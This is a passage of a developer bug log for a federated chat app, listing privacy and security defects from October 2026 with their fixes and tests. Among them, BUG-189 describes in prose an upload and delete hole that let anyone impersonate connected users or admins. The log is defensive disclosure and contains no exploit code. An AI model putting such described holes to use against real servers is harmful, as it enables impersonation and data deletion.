## BUG-177: a busy person's app told a caller they were online (FIXED next release, found 2026-10-09, fixed 2026-10-10)

Both apps answered a ring that arrived during another call (and the desktop app, during a voice
room too) with an automatic `reject`. A caller who cannot see the person online (hidden status,
BUG-172) learned they were there after all: an instant reject means someone is home. Found while
building the call gate (step B) and listed in PRIORITIES.

**Fixed.** A ring while busy is let ring out on the caller's side and nothing goes back, the same
way a blocked caller's ring is treated; the busy person sees "Missed call from <name>: you were in
another call or a voice room." Desktop: `on_ring` in `src/engine/call_relay.rs` (the message pump
calls it, and is 18 lines shorter); web: `handleVoiceCallMessage` in `web/chat/chat-voice-calls.js`.

**Test:** `engine::call_relay::tests::a_ring_while_busy_rings_out_and_leaves_a_missed_call_line`
and the busy part of `scripts/tests/block-web.test.js`'s ring test, each seen red with the old
automatic reject put back.

## BUG-178: Pin, Edit and React could send a private conversation's text to the server (FIXED next release, found 2026-10-10)

A pin, an edit and a reaction each name the channel their message was in, and the relay stored
and broadcast all three for any name it was given. Both clients offered them on every row: the
desktop app in DMs and P2P groups, the web chat in P2P groups (its group rows reuse the channel
row). So Edit and Pin sent a private message's text to the server in the clear; for an admin or a
moderator, a pin was kept in `pinned_messages` under `dm:...` or `p2pgroup:...` and broadcast to
everyone connected as a pinned message; a reaction told everyone who reacted to whom. Found by
the 10k web build. Checked on the live server the same day: its only two pins are in #general,
so nothing private was pinned there.

**Fixed, in three layers.** The relay accepts a pin, an edit or a reaction only for one of its own
rooms (`relay::handlers::utils::is_room`, a row in `channels`); both clients offer only Reply (and
the web's local Pin for me) on a DM or group row; and each send point refuses while a private
conversation is open (desktop `is_private_channel` in `src/gui/pages/chat.rs`; web
`privateViewOpen` in `web/chat/chat-messages.js`).

**Tests:** relay `pins_edits_and_reactions_are_only_for_this_servers_rooms` (socket level: the
refusals, nothing kept, the bystander hears only the room's pin); desktop
`dms_and_p2p_groups_are_private_and_rooms_are_not`; web, the BUG-178 test in
`scripts/tests/private-files-web.test.js`. Each seen red with its fix taken out.

## BUG-179: the desktop app wrote each DM file's decryption key into its log (FIXED next release, found 2026-10-10)

The upload worker logged the text it was about to send. For an encrypted DM attachment that text
is the `[[hum:file:v1]]` marker, which carries the file's AES-256-GCM key and nonce, so every DM
file's key went into `%APPDATA%/HumanityOS/logs/run.log` in the clear: anyone who read the log, or
a log attached to a bug report, could open the file at its upload address. Found by the 10k desktop
build while moving the attach code.

**Fixed.** The upload path (`src/gui/pages/chat/attach_send.rs`) logs only whether the send
happened, never the content.

**Not undone by the fix:** a log written before it keeps those lines. A person who sent DM files
from the desktop app before this release can delete `run.log` (and its rotated copies) in
`%APPDATA%/HumanityOS/logs/`.

## BUG-180: group conversations did not draw in the web chat (v0.1476.0 only, FIXED v0.1476.1, found 2026-10-10)

BUG-178's fix left the React button off P2P group rows, but `addChatMessage` (`web/chat/app.js`)
still looked that button up and hooked it unconditionally:
`el.querySelector('.react-btn').addEventListener(...)`. In a browser the lookup returns null, so
every group row threw before it was added and a group conversation showed nothing. Every test
passed: the test pages' fake DOM returned an element for any lookup. Found by the web fix batch
of the same day's review, a few hours after v0.1476.0 shipped.

**Fixed.** Every row control is looked up and checked before it is hooked, and a group row hooks
none of the controls it does not draw. The test harness gained an "honest page" option, where a
lookup the row's HTML does not hold returns null, and the group-row test uses it; it failed on
the v0.1476.0 code with "Cannot read properties of null (reading 'addEventListener')".

**Lesson:** a fake DOM that answers every lookup cannot catch a missing element. When a change
removes a control, test with a page that returns null for what is not there.

## BUG-181: a batch review of the week's safety work found about 30 defects at the seams (FIXED v0.1476.1 and v0.1477.0, found 2026-10-10)

After steps A to G and 10i to 10k shipped (v0.1466.0 to v0.1476.0), three read-only critics each
took one feature area and asked where the server, desktop and web halves disagree. Every
builder's own red-first tests had passed. Confirmed and fixed, each with a test seen failing:

- **Protocol messages dropped.** The relay's one-a-second limiter (shared with channel chat,
  measured in whole seconds) dropped a second `dm_put` in the same second, while both apps counted
  a friendship pass as given once sent; a quick tick change, or a web Accept (follow, then pass),
  could leave a friend holding only a withdrawn pass for good. Now `dm_put` has its own bucket
  (8 at once, then one a second; `src/relay/handlers/dm_rate.rs`), and both apps pace a pass sweep
  (web: six at once, then one per 1.1 s; desktop: three passes at once, then one per 2 s, because
  it counts each pass's self-copy too). Pacing only made a dropped pass rarer; spec 10l (the
  relay answers each tagged `dm_put` with `dm_put_ok` or `dm_put_refused`, and a pass counts as
  given only on `dm_put_ok`) is the real fix, found by a second review the same day. The channel-chat limiter's account age read milliseconds as
  seconds (every untrusted account "new" for ten minutes after a restart): fixed.
- **Reply carried private text into a public channel**: a reply begun on a DM or group message
  rode the next public post, with a file's marker and key on web and 80 bytes on desktop (where
  the byte cut could also crash on non-Latin text). A reply now belongs to the conversation it was
  begun in and never carries a marker.
- **Group removal**: web members kept sending under the old key; a removed person could rejoin
  with their old ticket and be re-keyed; a Remove that could not read the current key overwrote
  an old one; group history returned the oldest 200 messages. All fixed on the relay
  (`invite_postdates_removal`, `epoch_key_refusal`, newest 200) and both apps.
- **Reports**: a reported admin or moderator saw (and could decide) the report about themselves;
  `owner` was left out of staff. Fixed on the relay.
- **Protected setup**: the status line promised "only friends" while groups stayed open; starting
  a group, invites and friend codes were not locked; a web PIN opened a 10-second window; a
  damaged desktop config turned the lock off (it now has its own atomically written file); the
  two apps disagreed on the approved list, the files hidden from non-friends and a request from
  someone already followed. All aligned.
- **Smaller**: web "Pin for me" on group rows stored private text under the public channel; a web
  pass echoed from another device was added, not replaced; reach words differed between the apps;
  Send request stayed live after a refusal; the desktop members list stopped at 50 (now searchable);
  the scratchpad uploaded files in the clear (now encrypted, marker kept locally); the admin erase
  confirmation said "everything" though moderation records are kept.

v0.1476.0's own BUG-178 fix broke web group rows outright (BUG-180), shipped as v0.1476.1.

**A side effect, accepted under the no-backwards-compatibility rule:** the desktop protected
setup moved from config.json to its own `protected_setup.json`, so a setup turned on with
v0.1473.0 to v0.1476.x reads as off after updating and has to be turned on again (said in the
v0.1477.0 release notes). A second review of the fixes also found a re-seal refusal for members
whose key was deleted, a re-invite left out of the group key, and a Windows panic in the chat
limiter in the first minutes after boot; fixed in v0.1478.0 (BUG-182).

## BUG-182: a friendship pass the server refused still counted as given, and a removed member let back in never got the group key (FIXED v0.1478.0, found 2026-10-10)

A second review, of BUG-181's own fixes, found six more:

- **A refused pass counted as given.** Pacing (BUG-181) made the relay's refusals rarer, but the
  relay still never said which `dm_put` it refused, and both apps recorded a pass as given the
  moment it was written to the socket, withdrawing the one it replaced. A refused re-issue left a
  friend with no pass while the app showed one standing, and a pass recorded as given is never
  sent again. Spec 10l: a pass put carries a `ref`; the relay answers `dm_put_ok` or
  `dm_put_refused` to the sender alone (`src/relay/handlers/dm_answer.rs`); a pass counts as given
  only on `dm_put_ok`, and its self-copy (how my other devices learn of it) waits for that too. A
  pass never answered is kept as "perhaps given" (desktop `passes_unanswered`, web
  `passesUnsure`, at most four per friend) and withdrawn with the rest, and by the next pass the
  server takes. An untick still takes effect at once: the passes allowing what was unticked are
  withdrawn as the new pass goes out, not when it is taken.
- **A removed member let back in never got the key.** Both apps remembered a removal so that a
  slow re-key could not undo it, and never forgot it. Now a member list asked for after the
  removal that names the person again counts as a rejoin (web `_rosterSeen`, desktop
  `group_remove::left_out`).
- **A re-seal was refused for a member with no key on file**: the relay now counts only members
  whose Kyber key it holds.
- **The chat limiter could panic on Windows** in the first minutes after boot (an `Instant`
  subtraction below the clock's start); it no longer subtracts.
- **The desktop's recovery-phrase lock line pointed to the web chat**; it now draws only its
  first sentence.
- **The protected setup turning off on update** (BUG-181's accepted side effect) was confirmed and
  left as documented.

## BUG-183: the web scratch pad uploaded files as plain public files, and scratch pad rows on both clients offered Edit and React (FIXED v0.1479.0, found 2026-10-10)

The scratch pad says "Local only. Nothing sent to anyone." The desktop app made a scratchpad file
encrypted, with its marker kept on the device, in v0.1477.0 (BUG-181). The web chat did not: a
picture pasted, dropped or picked there went through the public channel's path, a plain upload
at a public address. Separately, on both clients a scratch pad row still offered React, Edit and
(for staff) Pin and Delete, each of which sends the row's words or a reference to them to the
server. The relay keeps none of it (BUG-178's `is_room` refuses a room it does not have), but the
words left the device.

Fixed: the web treats the scratch pad as a private conversation for files
(`chat-messages.js` `privateConversationNow` returns `scratch`, the marker is kept by `app.js`
`scratchPadKeep`), and its rows are private rows (`SCRATCH_PAD_ROW`); the desktop's
`is_private_channel` counts `scratchpad`. Found by checking the PRIORITIES follow-up "the
scratchpad still uploads a picked file as a plain public file" against both clients: the desktop
half was done, the web half was not.

## BUG-184: the desktop app could file a friend's DM as a contact request while their pass waited for the server's answer, and neither app checked its own call setting on a ring (FIXED v0.1480.0, found 2026-10-10)

v0.1478.0 (spec 10l) keeps a pass that was sent but never answered as "perhaps given": the relay
may have stored it, and then it lets that friend through. The web chat's own check on an
arriving DM counted those passes (`passMayHeld`); the desktop app's (`DmStore::admits_dm_from`)
read only the passes on record, so a friend whose pass answer was lost had their DM text dropped
and filed under Requests while the relay had let it through. Now `passes_held_by` counts both,
and `admits_from` serves every kind.

And the follow-up from step B: a ring was checked only by the relay. Each app now checks its own
"who can reach me" setting for calls too (desktop `engine/call_relay.rs` `on_ring`, web
`chat-voice-calls.js` `ringIgnored`), so a ring an older or misconfigured server passes on anyway
is ignored the way a blocked caller's is: no screen, no chime, no notification and nothing sent
back. Until the app has its settings and passes loaded, the relay's check stands.

## BUG-185: every player in view was sent another player's health, inventory, experience and quests (FIXED v0.1481.0, found 2026-10-10)

The relay told anyone with a player in view all of that player's game components, less only
their home plot (`game_interest.rs` `components_seen_by_others`, used by the welcome, `game_in_view`,
`game_interact_result` and `game_entity_detail`): health, stamina, inventory, experience,
reputation, completed quests and the current quest. No client read any of it for anyone but
themselves. Found while adding the player's key to the same entry, so that Block reaches the game.
Now another player is sent only a player's name, look and identity key
(`PLAYER_FIELDS_SEEN_BY_OTHERS`); a crew member or a thing keeps its components, and a player's
own welcome entry keeps all of theirs.

The same release takes Block into the game (design section 4.5, "Game figure and name"): the key
reaches the desktop's `RemotePlayer` from the join and the snapshot entry, and a blocked key's
figure and name are not drawn (`engine/block.rs` `hides_player`).

## BUG-186: a permission taken away on one device could be given back by the person's other device; the desktop asked the server for a DM's history (FIXED v0.1482.0, found 2026-10-10)

Two read-only reviews of v0.1478.0 to v0.1481.0 (one per feature area, reading the server, desktop
and web halves side by side), then spec 10m in `docs/design/blocking-and-safe-mode.md`:

- **An untick could come back.** 10l holds a pass's self-copy until the server takes the pass. When
  an untick's new pass was refused, the person's other device never heard the new choice: it saw
  only the old pass withdrawn, and the web chat then minted the defaults, giving back what had been
  unticked; the desktop kept showing the old pass. Now an untick's self-copy goes at once, before
  the withdrawals, and a device that sees its pass withdrawn by another of the person's devices
  marks that friend and sends them no pass of its own until it hears the choice (R2, R3).
- **The desktop followed on a contact request the server refused** (R1); **an untick did not take
  back a pass still waiting for its answer** when the standing one already matched (R4); **a late
  echo of a pass being withdrawn was adopted again** (R5); **a second request could go while one
  waited**, and Unfollow left a waiting send (R6).
- **A pass refused by the friend's own setting was resent on every member list**, repeating a "Not
  delivered" offer every minute (R7).
- **The new ring check could drop a call the person allowed**: each app read its own group list,
  which goes stale, under "Friends and people in my groups"; group membership is now the server's
  call there (R8).
- **A blocked player's name was still in the game's HUD list** (R9).
- **The scratch pad sent a typing indicator on every key** on both apps; the desktop lost its
  scratchpad notes (and so the only key to a file put there) on reopening; a few web scratch pad
  rows still offered server actions (R10).
- **Found while checking those: the desktop asked the server for a DM's history.** Opening a DM (and
  reconnecting with one open) requested `/api/messages?channel=dm:<their key>`, which the server
  answered with nothing but which put who the person talks to into the web server's request log.
  Groups and the scratchpad did the same. Checked on the live server 2026-10-10: three such lines in
  the oldest rotated nginx log, which rotates them out within a day; none in the relay's own log.
  Now the desktop asks only for a server's own rooms (`engine/net_route.rs` `history_channel`).

## BUG-187: a friend's ticks were rebuilt from pass echoes, so a choice made on one device could be lost or reversed on another (FIXED v0.1483.0, found 2026-10-10)

A review of 10m (BUG-186) found more orderings in which a person's own devices disagreed about what
a friend may do: an untick made offline on the desktop, then a tick on the web, gave the unticked
permission back; the desktop drew a marked friend's old ticks, so one click re-granted them; an
older pass echo read after a newer one left the friend with no pass while a device believed one
stood; the refused pass of an early self-copy was recorded as given on the other device; an Unfollow
made offline never reached the person's other devices; and the web kept scratch pad notes (with any
file's key) in plain browser storage shared by every identity. All came from one root: the ticks
were rebuilt from echoes of passes, which arrive late, out of order or not at all. Spec 10n makes
the choice its own signed note to the person's own mailbox, the block list's pattern, with passes
following it on every device. Each two-device sequence is a test on both clients.

## BUG-188: the 10n parity review, and the operator's chat and upload report (FIXED v0.1483.0, found 2026-10-10)

**Parity (spec 10o).** A read-only review of the two 10n halves side by side found: the web sent an
ordinary friendship pass to someone whose contact request had timed out (it owed one to anyone
with an unanswered pass); a queued offline Unfollow on the web was sent after a newer Follow or a
Block, undoing the newest Follow; the desktop sent a queued choice note after a Block it learned
later, so two devices fought over passes; withdrawals could go before queued notes on the desktop;
and on both, every device of a person receives every mailbox page, so one device's fetch could
start another's sweep before it had read its own mail, and a live DM moved the read position past
rows never read. The relay now echoes a `ref` on each fetch's pages, and each device counts only
its own.

**The operator's report, desktop app.** (1) The image viewer: after a picture was closed by clicking
the dimmed screen, the next one opened BEHIND it, and its Download closed it instead (the backdrop
and the window shared a layer and egui raises whichever was clicked last; the shared dialog widget
had the same fix in v0.849, the viewer never got it). (2) A long post grew the composer DOWN past
the window's edge (the bar was a fixed 52 px); it now grows upward to 45% of the chat area, then
scrolls. (3) A video upload failed with "Error parsing multipart/form-data request": the relay read
uploads whole into memory under axum's default 2 MB body limit, below every role's limit; both apps
refused anything over a fixed 6 MB; nginx capped the route at 6 MB. Now the route's limit is the
1 GB ceiling, a request declaring more than the uploader's role allows is refused before it is read,
the file streams to a part file outside the served folder, each person's peer-list entry carries
their own `upload_limit_mb`, and both apps check against it in a server's room (6 MB stays for
private conversations, whose files are decrypted in memory on the receiving side). The nginx cap
(`scripts/nginx/humanity.conf`) changes on the server only with the operator's approval.

## BUG-189: anyone could upload as anyone connected, and delete any asset as an admin, by naming their key (FIXED v0.1484.0, found 2026-10-11)

A read-only review of the new upload path (v0.1483.0) found that `POST /api/upload?key=<key>` only
checked that the key was connected, never that the sender owned it, and anyone can list the
connected keys (`GET /api/peers`). So anyone could upload as anyone connected, with their role's
limit and under their name (`&share=1` publishing it in the Shared Files library as theirs), and push
their own uploads out of the keep-N list. `DELETE /api/assets/{id}?key=<key>` and the marketplace's
listing-image routes trusted a bare key the same way; naming an admin's key deleted any asset. The
hole was old; the 6 MB edge cap and axum's 2 MB default had kept uploads small, and v0.1483.0 raised
both. The live upload cap was put back to 6 MB within the hour, before anything was fixed; the
server's log showed no upload but the review's own probes.

Fixed: uploads, asset deletes and listing images take the session's upload token only (each person
gets it in their own peer-list entry); the desktop app now keeps and sends it, and the web never falls
back to the key. Also from the review: the Roles "upload" switch is enforced; a picture is known by
its extension too (the desktop's Files page sent photos as application/octet-stream, so they skipped
the metadata strip and kept their GPS position) and is held to 64 MB and processed off the async
executor; part files are removed on every error path and at start; the desktop shows the server's
refusal to the person instead of only logging it; a private conversation's limit is never over the
person's own.

## BUG-190: a phone video keeps where it was filmed (FIXED v0.1485.0, found 2026-10-11)

The relay strips location and camera data from pictures before they are stored
(`crates/humanity-protocol/src/strip_metadata.rs`), but videos are stored as they arrive. Phone cameras write the
recording's location into an MP4's metadata (Apple's `com.apple.quicktime.location.ISO6709` key in
`moov/meta`, the `©xyz` atom in `moov/udta` on Android and others, the 3GPP `loci` box, XMP in a
`uuid` box), so a phone video sent to a public channel, Shared Files or the Media page publishes
where it was filmed. Found while writing the resumable-upload spec (docs/design/files-showcase.md).
Fixed: an in-place strip (crates/humanity-protocol/src/strip_video_metadata.rs) zeroes those boxes, syncs, then renames them
`free`, the same size (no re-encode, nothing moves, so the sample offsets stay right), in both upload
routes (upload_rules.rs `finish_video`, later `finish_file_as`); a video whose boxes cannot be read through
is refused on public shelves. HEIC and AVIF photos, which kept their GPS the same way, are cleaned in place
too (crates/humanity-protocol/src/strip_heif_metadata.rs). Not covered: location recorded inside the video stream itself
(GoPro, DJI, some dashcams).

## BUG-191: profiles never replicate between servers, because nothing signs them (FIXED v0.1490.0, 2026-10-12; found 2026-10-11)

Found while checking how profile timestamps are set (docs/design/interplanetary.md, rule 3). When a
person saves their profile, the relay stores it in `signed_profiles` with an EMPTY signature and
gossips it to its federated peers with an empty signature (src/relay/handlers/msg_handlers.rs, the
profile save; its comment still says peers "accept empty-sig gossip under the trust-by-source
model"). Since 2026-08-13 a receiving server refuses any profile gossip without a signature
(`should_accept_profile_gossip`, src/relay/handlers/federation.rs), and no app signs a profile, so
every gossiped profile is refused and profiles do not replicate today. Nothing is exposed (an
unsigned profile is refused, which is the safe direction), and nobody runs a second server yet, but
the docs described replication as shipped (CLAUDE.md's Cryptography table, ROADMAP `[done]`,
docs/network/server_federation.md), now corrected.

Second part: the timestamp is the ORIGIN SERVER's clock (`now_millis` at save), and "latest
timestamp wins" between servers with up to 24 hours ahead accepted, so a server whose clock runs
fast would win every conflict. The fix, with federation activation: the apps sign `profile_v1`
themselves (Dilithium3, the preimage `verify_profile_signature` already checks) and date each edit
after the newest one they have seen (`max(now, last + 1)`, as the friendship choice notes do).

**Fixed 2026-10-12** (plan and as built: `docs/design/bug-191-profile-copies-plan.md`). The copy
other servers keep is now signed by the person's own apps, never by a server:
- The contract is `crates/humanity-protocol/src/profile_copy.rs`: the public copy (every field the person keeps for
  friends blanked), the pinned words signed, the limits, and `next_copy_time` (after the newest copy
  seen for that server, so a fast clock wins nothing). A shared fixture
  (`scripts/tests/fixtures/profile-copy-v1.json`) holds the desktop app and the website to the same
  bytes.
- The relay asks each of the person's signed-in devices to sign after a save (`sign_now`), keeps a
  copy only when it asked, the signature checks over its own rebuild of the copy, and the copy is
  newer and at most a day ahead, then passes it to every linked server
  (`src/relay/handlers/profile.rs`). It never stores or passes on an unsigned copy, and drops any it
  held at start.
- A receiving server holds a copy to the save's limits, keeps a withdrawal in place of the copy,
  passes on copies of its own people (never back to the link they came from), and sends a new link
  its own copies (`src/relay/handlers/federation.rs`).
- Going unlisted signs a withdrawal; erasing your own account sends one before the erase. An admin's
  erase of someone else cannot, since only the person's own key can sign a withdrawal, and the admin
  erase confirmation says so.
- Proven on real relays in `tests/federation_two_relays.rs`: a saved profile reaches the linked
  server with only what anyone may see, unlisted leaves a withdrawal and both answer not found, a
  server linked later gets the current copy, and an erase withdraws it.

## BUG-192: chat between united-humanity.us and public.guide was down from 2026-09-06 to 2026-10-11 (FIXED, found 2026-10-11)

public.guide is the operator's second relay, federated with united-humanity.us to keep chat alive if
one goes down. When server identity moved from Ed25519 to Dilithium3 (2026-09-06), every server got
a new key, and a peer pinned before that "must be re-pinned" (CLAUDE.md's Cryptography table). Nobody
did: public.guide still ran v0.1147.0 from August, could check only the old kind of signature, and
knew united-humanity.us only by its old key, so it refused every hello ("hello from unknown server").
united-humanity.us reconnected every 6 seconds for five weeks (about 14,000 log lines a day), because
its connection loop reset the wait to 5 s on every connect, and a link refused a second later counts
as a connect. Found when the operator asked about the log noise after v0.1485.0.

Fixed on 2026-10-11, with backups of both databases first:
- public.guide updated to v0.1485.1 (the relay binary built on united-humanity.us, the repo checked
  out at the release for its data files, the web root synced the way the deploy does it), its
  migrations from v0.1147.0 ran cleanly; its watchdog, which had failed on every run because its
  script is not executable in git, runs again (the repo now marks the script executable).
- Each server's current key pinned on the other, read from the other's own /api/server-info over
  HTTPS, the same discovery an add does. Both relays restarted; each accepted the other's hello, the
  welcome carried #general and #announcements, and the link holds.
- In code (released with the next version): the wait between tries doubles up to 5 minutes until a
  link holds for a minute; the connection loop reads the pin fresh on every try; after three quick
  drops in a row the log says the peer may not trust this server's current key and how to re-check;
  a "Re-check key" action re-reads a peer's key from its server-info and pins it (Server Settings >
  Federation on the desktop, the Admin page's federation list on the web, `/server-recheck`, and
  the admin API's `recheck`); and adding a server by key accepts today's 3,904-character keys (it
  still asked for 64, the old Ed25519 length, and refused every current key).

So it cannot happen again by drift: public.guide now runs `scripts/relay-follow-releases.sh` hourly
(systemd `humanity-relay-follow.timer`, installed 2026-10-11), which takes each new release with a
database backup, a checksum check, a health check and a full roll-back; documented for any
self-hosted node in docs/admin/SELF-HOSTING.md, "Staying current by itself". Its update path is
first exercised by the next release.

## BUG-193: the desktop app took everyone's profile as the person's own (FIXED v0.1486.0, found 2026-10-11)

Found by the desktop agent building Files in messages. The server sends every profile as
`profile_data`: the person's own copy, and anyone else's (to everyone when someone saves theirs,
and as the answer to a profile request, which is addressed to the asker). The desktop applied every
one to the person's own profile (`src/engine/frame_ws_poll.rs`), so whenever anyone on the server
saved their profile, the desktop showed that person's name, bio and picture as its own; and a Save
on the Profile page then sent the other person's picture as the person's own. `target` cannot tell
them apart (an answer about someone else is addressed to you too). Fixed: only a profile naming the
person this socket signed in as is theirs (`src/gui/pages/own_profile.rs` `names_socket`). The
website already compared the name.

## BUG-194: saving the profile on the desktop wiped the fields it does not edit (FIXED v0.1486.0, found 2026-10-11)

The relay saves a profile update WHOLE: a field left out is saved empty. The desktop's Profile page
Save sent only the bio, the picture, empty links and a directory-only privacy map; the privacy tier
choice sent the same; the directory checkbox in Privacy sent the bio alone. So any of them wiped the
banner, pronouns, location, website and links set on the website, its per-field privacy choices,
and (the checkbox) the picture. And the bio box was never filled from the server (the own copy went
into a different field), so a Save from a fresh start wiped the bio too.

Fixed: the relay now puts the person's privacy map on THEIR OWN copies (the one sent on connect and
the echo of each save; never the public copy or an answer to anyone else, `RelayMessage::ProfileData`
`privacy`), which is also how an app tells its own complete copy from the public copy of its save.
The desktop keeps that copy per server and every save sends the whole profile from it
(`own_profile.rs` `whole_update`, used by the Profile page, both privacy senders and Files in
messages): this device's bio and picture, the server's copy for the rest, and the server's privacy
map with only the directory choice changed. A copy coming in fills the Profile page's bio, picture
and directory choice where the person has not changed them since (`take_in`), so an unsaved edit
stays. A server older than v0.1486.0 sends no privacy map, and there the desktop saves as before.

## BUG-195: the website pushed its stored profile on every connect, undoing changes made elsewhere (FIXED v0.1486.0, found 2026-10-11)

Found checking the website's side of BUG-194. Chat pushed the profile stored in the browser on every
connect, and took the server's copy only when its store was empty, so a change made on the desktop
or another browser was undone the next time this browser connected.

Fixed in Chat: only a change made in this browser goes (the /profile page marks its save unsent,
`humanity_profile_unsent`, cleared once it has gone), and with nothing waiting, the person's own
complete copy from the server replaces the network fields of the stored profile (`adoptOwnProfile`
in `web/chat/chat-profile.js`; the public copy of their save, which carries no privacy map, is not
taken). A waiting "Accept files from" goes only after the server's copy has been taken in.

The /profile page keeps its own drafts (`humanity_profile_full_v1`, saved as you type) and privacy
locks (`humanity_profile_privacy`), and filled a field from the stored profile only when it was
blank, so it would have shown, and on save sent back, the older text. Now a page field follows the
server's copy where it still holds what the stored profile held, which is what last went to the
server or came from it (`followOnProfilePage`, the desktop's `take_in` rule), so a field being
typed there stays; an open /profile tab shows the change at once (its `storage` listener).

## BUG-196: profile saves built on the wrong copy, or counted done before the server took them (FIXED v0.1486.0, found 2026-10-11)

Found by the batch review of the BUG-193 to BUG-195 fixes (four critics, 2026-10-11), before any
of them shipped. The first fixes made every save send the whole profile from the server's own copy,
but the copy was not always the right one, and a save could count as done when the server had
turned it down:
- **Desktop, after a server switch.** The own copy came only from the active socket's connect and
  save echo, and a switch to a server kept open in the background unparks a live socket with no
  fresh connect, so no copy for it ever came; a save there went out with banner, pronouns,
  location, website, links and the website's privacy choices empty, and the bio and picture of the
  server switched from. Fixed in `src/gui/pages/own_profile.rs`: one copy per server, filed by every
  socket including the background ones (`src/engine/bg_connections.rs`), asked for with a
  `profile_request` for the person's own name when a server has sent none (the relay now answers
  that with the complete own copy, privacy map included), and every save (`want_save`) is sent by
  `pump` once that server's copy is here and its limit of one update per 30 seconds allows. A
  switch shows that server's profile on the Profile page.
- **Desktop, "Accept files from".** It counted as saved when sent, so an update the relay turned
  down (its 30-second limit after a privacy tier change, a link that is not https) was lost, and
  the server's old word was then taken back as another device's choice. Now it waits until the
  server's copy carries it, and goes once per choice and server in a run of the app.
- **Relay, linked devices.** The echo with the privacy map went only to the key that saved, but one
  name can hold several keys (a link code adds one), so a linked device kept an older map and its
  next save undid the first. The own copy now goes to every key under the name.
- **Website.** A privacy level's directory choice was never sent once only changes made here went
  (it did not mark itself as a change), and a save the relay turned down counted as sent, so the
  server's older copy then replaced it in the browser and on the /profile page. The website now
  records WHICH fields were changed here (`web/shared/profile-changes.js`), sends them on top of the
  server's copy once that has been heard, and forgets a change only once the server's copy carries
  it; "Accept files from" likewise counts as saved only on that copy.

A second review of these fixes (same day) found more, all fixed in the same release:
- **Desktop:** a socket's new sign-in now drops that server's copy (another device may have saved
  while it was down) and waits for the fresh one; a new identity (Settings, or a recovery phrase)
  drops every copy, so a save under the new key never carries the old one's fields; a choice of
  "Accept files from" made again after another device's was taken goes again (what had been sent
  was never forgotten); the Profile page says "Not saved" when the server never answers a save
  (and when the recovery-phrase guard stops one) instead of a later "Saved"; the bio box holds 280
  characters.
- **Relay:** a person's own profile request that cannot be read sends nothing (an empty copy would
  be taken as the server's); the bio, pronouns and location limits count characters, as the words
  always said (bytes refused a bio in Greek, Hindi or Japanese well under 280 characters); this
  server's own copy of someone no longer here leaves out the fields kept for friends.
- **Website:** a bio the server tidies (it takes out "<" up to ">" and every ">") is compared the
  way the server keeps it, so it no longer stays waiting for good and goes back over bios saved
  elsewhere; a new socket hears the server's copy again before anything goes, and what waits then
  goes on it (a change made while the socket was down, including "Accept files from", was not sent
  until the page was reloaded).

## BUG-197: fields kept for friends were shown to anyone by two HTTP lookups (FIXED v0.1486.0, found 2026-10-11)

Older than the profile work; found by the same review. A person can keep pronouns, location and
website for friends ("private" in their privacy map), and the chat's profile request respects it.
But `GET /api/members/{key}` returned the location whatever the map said, and the copy of the
profile kept for other servers (`signed_profiles`, served by `GET /api/profile/{key}` and gossiped)
was stored whole. Fixed: the member lookup takes the public view of the profile; the copy for other
servers leaves out every field kept for friends (`storage::profile::public_field`); and
`/api/profile/{key}` applies the person's privacy map as it is now to a local account's copy, so a
copy cached before the fix is answered correctly too.

## BUG-198: removing a federated server did not close a link that was already up (FIXED v0.1486.0, found 2026-10-11)

Older than BUG-192's fix; found by the same review. The connection loop checked the registry only
between connections, and a healthy link (pinged every 30 seconds) may never drop, so after an admin
removed a peer ("This server no longer federates with that peer") chat kept flowing to it. Both
directions now watch the registry while the link is up and close within 15 seconds of a removal
(`until_removed`, `REGISTRY_CHECK_SECS`), and a registry that cannot be read is no longer taken as
a removal that stops the loop for good.

## BUG-199: kept copies of private files: leftovers and a lost copy (FIXED v0.1486.0, found 2026-10-11)

Found by the same review, both small. Desktop: a write cut off mid-file (the app closed) left a
`.tmp` outside the cap that "Clear kept files" did not remove; now making room removes one over an
hour old and Clear removes them all (`src/net/kept_files.rs` `leftovers`). Website: two files
opened at once (a DM's pictures open together) could interleave, and the first one's trim took the
second's fresh copy for a leftover; keeping, trimming and clearing now wait for each other on the
page (`web/shared/kept-files.js`).

## BUG-200: "Accept files from" can flip when one person uses two servers (FIXED in both apps 2026-10-11, found 2026-10-11)

Older than the profile fixes (the HTTP version did the same); found by the second review of
BUG-196. The choice is one setting per device but is published in the person's profile on each
server separately, and only to the server the app is on. A server that was never sent the latest
choice still holds the old word, and while nothing waits the app takes a different word on a server
as another device's newer choice, so switching to that server can turn the setting back. The fix:
publish a choice to every server the device is signed in to (each background socket holds its
server's own copy, which is what a whole-profile update needs), and take another device's choice
only when a server's word has changed since this device last saw it (a device that has never made
a choice itself takes the server's word on first sight). Both apps.

Seen again in a real two-browser run (2026-10-12): on a fresh server the receiver's browser still
said "anyone" while the server held the default "friends" (no profile row there yet, so nothing
waited and nothing was sent), and the sender's app, going by the server, refused to offer a
device-to-device file. Choosing the setting again published it. The fix above covers it: a
server with no profile for the person, or a different word, gets the device's own choice.

**Website, fixed 2026-10-11.** The browser now keeps, for each server, the word it last saw that
server hold (`hos_files_accept_seen`, a map keyed by the server's did:hum, or its address when the
server gives none) and whether the person has ever changed the setting in this browser
(`hos_files_accept_chosen`; a browser that only took a server's word, or never touched it, has no
mark). When the server's word arrives (my own complete copy of my profile, the one carrying my
privacy map; or, when the server holds no profile for me, the channel list with no copy before it,
which means "friends"): a choice waiting here goes as before and counts as saved on the echo; a
word changed since this browser last saw that server is another device's choice and is taken
(never one more open than now while the protected setup is on); otherwise, if the word differs,
a browser where the person chose sends its own choice there (marked waiting, so it rides the whole
profile and is confirmed by the echo) and one where they never chose takes the server's word. The
word is remembered once settled (the echo, a take, or already the same); one the protected setup
refuses is not remembered, so it never becomes a reason to send over it. The rule is
`acceptServerStep` in `web/shared/files-in-messages.js`; `web/chat/chat-profile.js`
(`filesAcceptHeard`, `ownProfileSettled`, `ownProfileArrived`, `filesAcceptChanged`) applies it.
The public copy of a save of mine (no privacy map) no longer counts as hearing my profile. A web
page talks only to the relay at its own address, and a browser keeps a separate store for each
address, so on the website a second server is mostly the same address with a new database (a new
did:hum) or a test relay; keying by did:hum covers both. Tests:
the BUG-200 section of `scripts/tests/private-files-web.test.js`, each seen red against a break
(listed at the file's end). A browser that chose before this change carries no mark, so it counts
as never having chosen until the setting is changed once (no compatibility shim, by the
pre-launch rule).

**The desktop app, fixed (2026-10-11).** The config now keeps two more things with the setting
(`FilesInMessages` in `src/net/files_policy.rs`, both defaulting so an older config loads):
`accept_chosen`, true once the person changes the setting on this device (a device that only ever
took a server's word has false), and `accept_seen`, the word this device last saw each server hold
once settled. When the own copy of the server the app is on comes in, `files_policy::accept_step`
